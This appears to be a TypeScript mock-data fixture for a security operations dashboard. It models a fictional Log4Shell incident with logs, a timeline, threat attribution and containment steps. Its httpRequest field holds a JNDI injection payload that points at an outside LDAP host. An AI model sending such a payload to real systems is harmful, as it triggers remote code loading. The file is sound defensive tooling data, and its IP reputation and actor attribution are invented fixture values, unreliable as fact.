import type { InvestigationData } from "../types";

export const mockInvestigationData: InvestigationData = {
  summary: {
    investigationId: "INV-2026-0894",
    incidentId: "INC-9042",
    severity: "Critical",
    status: "Investigating",
    analyst: "Sarah Connor",
    createdTime: new Date(Date.now() - 1000 * 60 * 60 * 2).toISOString(), // 2 hours ago
    lastUpdated: new Date(Date.now() - 1000 * 60 * 15).toISOString(), // 15 mins ago
    duration: "2h 15m",
  },
  caseDetails: {
    attackSummary: "A critical severity alert was triggered by the WAF indicating a Log4Shell exploit attempt targeting the primary API Gateway. The attack payload was obfuscated within the User-Agent header. Subsequent lateral movement was detected towards the internal database subnet.",
    detectionRule: "WAF: Log4Shell JNDI Injection Pattern",
    mitreMapping: ["T1190 - Exploit Public-Facing App", "T1059 - Command and Scripting Interpreter"],
    threatIntelligence: {
      actor: "Lazarus Group (Suspected)",
      confidence: "High",
      campaign: "Operation DreamJob"
    },
    affectedAssets: [
      { name: "api-gw-prod-01", type: "Gateway", ip: "10.0.10.5", criticality: "High" },
      { name: "db-main-cluster", type: "Database", ip: "10.0.20.100", criticality: "Critical" }
    ],
    networkFlow: {
      source: "185.199.108.153:44923",
      destination: "10.0.10.5:443",
      protocol: "TCP",
      bytesSent: 1450,
      bytesReceived: 320
    },
    httpRequest: {
      method: "GET",
      url: "/api/v1/authenticate",
      userAgent: "${jndi:ldap://185.199.108.153:1389/Exploit}",
      payload: "N/A (GET Request)"
    }
  },
  evidence: [
    {
      id: "EVD-01",
      type: "Log",
      title: "WAF Block Log",
      timestamp: new Date(Date.now() - 1000 * 60 * 115).toISOString(),
      content: `[2026-07-30T14:22:15Z] WARN WAF: Blocked request from 185.199.108.153. Reason: Log4Shell JNDI Injection Signature Match. Header: User-Agent`,
      isKeyEvidence: true
    },
    {
      id: "EVD-02",
      type: "IOC",
      title: "Malicious IP Address",
      timestamp: new Date(Date.now() - 1000 * 60 * 110).toISOString(),
      content: `IP: 185.199.108.153\nReputation: Malicious\nTags: Botnet, Scanner, Log4J\nFirst Seen: 2026-07-01`,
      isKeyEvidence: true
    },
    {
      id: "EVD-03",
      type: "Log",
      title: "Database Auth Failure",
      timestamp: new Date(Date.now() - 1000 * 60 * 105).toISOString(),
      content: `[2026-07-30T14:32:15Z] ERROR DB-AUTH: Failed login attempt for user 'postgres' from internal IP 10.0.10.5.`,
      isKeyEvidence: false
    }
  ],
  timeline: [
    {
      id: "TL-01",
      time: new Date(Date.now() - 1000 * 60 * 120).toISOString(),
      title: "Initial Exploit Attempt",
      description: "Exploit payload delivered via User-Agent to API Gateway.",
      actor: "185.199.108.153",
      type: "Detection"
    },
    {
      id: "TL-02",
      time: new Date(Date.now() - 1000 * 60 * 115).toISOString(),
      title: "Incident Created",
      description: "SIEM automatically generated INC-9042 based on WAF alerts.",
      actor: "System",
      type: "Creation"
    },
    {
      id: "TL-03",
      time: new Date(Date.now() - 1000 * 60 * 100).toISOString(),
      title: "Investigation Started",
      description: "Sarah Connor claimed the incident and began analysis.",
      actor: "Sarah Connor",
      type: "Investigation"
    },
    {
      id: "TL-04",
      time: new Date(Date.now() - 1000 * 60 * 85).toISOString(),
      title: "Evidence Collected",
      description: "Added WAF logs and Threat Intel context to workspace.",
      actor: "Sarah Connor",
      type: "Evidence"
    }
  ],
  correlationGraph: {
    nodes: [
      { id: "INC-9042", label: "INC-9042", type: "Incident" },
      { id: "185.199.108.153", label: "185.199.108.153", type: "IP" },
      { id: "api-gw-prod-01", label: "API Gateway", type: "Host" },
      { id: "db-main-cluster", label: "DB Cluster", type: "Host" },
      { id: "T1190", label: "Exploit Public-Facing App", type: "Technique" },
      { id: "Lazarus", label: "Lazarus Group", type: "Threat" }
    ],
    links: [
      { source: "185.199.108.153", target: "api-gw-prod-01", label: "Exploit Attempt" },
      { source: "api-gw-prod-01", target: "INC-9042", label: "Triggered" },
      { source: "api-gw-prod-01", target: "db-main-cluster", label: "Lateral Movement" },
      { source: "185.199.108.153", target: "Lazarus", label: "Attributed To" },
      { source: "INC-9042", target: "T1190", label: "Mapped To" }
    ]
  },
  relatedIncidents: [
    { id: "INC-8992", similarity: 95, technique: "T1190", severity: "Critical", status: "Resolved" },
    { id: "INC-9015", similarity: 78, technique: "T1190", severity: "High", status: "Investigating" },
    { id: "INC-8501", similarity: 45, technique: "T1059", severity: "Medium", status: "Resolved" }
  ],
  recommendedActions: [
    { id: "ACT-01", title: "Isolate API Gateway", description: "Temporarily isolate api-gw-prod-01 from the internal database subnet.", category: "Containment" },
    { id: "ACT-02", title: "Block IP", description: "Add 185.199.108.153 to the global firewall blocklist.", category: "Containment" },
    { id: "ACT-03", title: "Monitor DB Auth", description: "Enable strict monitoring on db-main-cluster for failed authentication attempts.", category: "Monitoring" },
    { id: "ACT-04", title: "Escalate to Tier 3", description: "Lateral movement confirmed. Escalate for deep forensics.", category: "Escalation" }
  ]
};
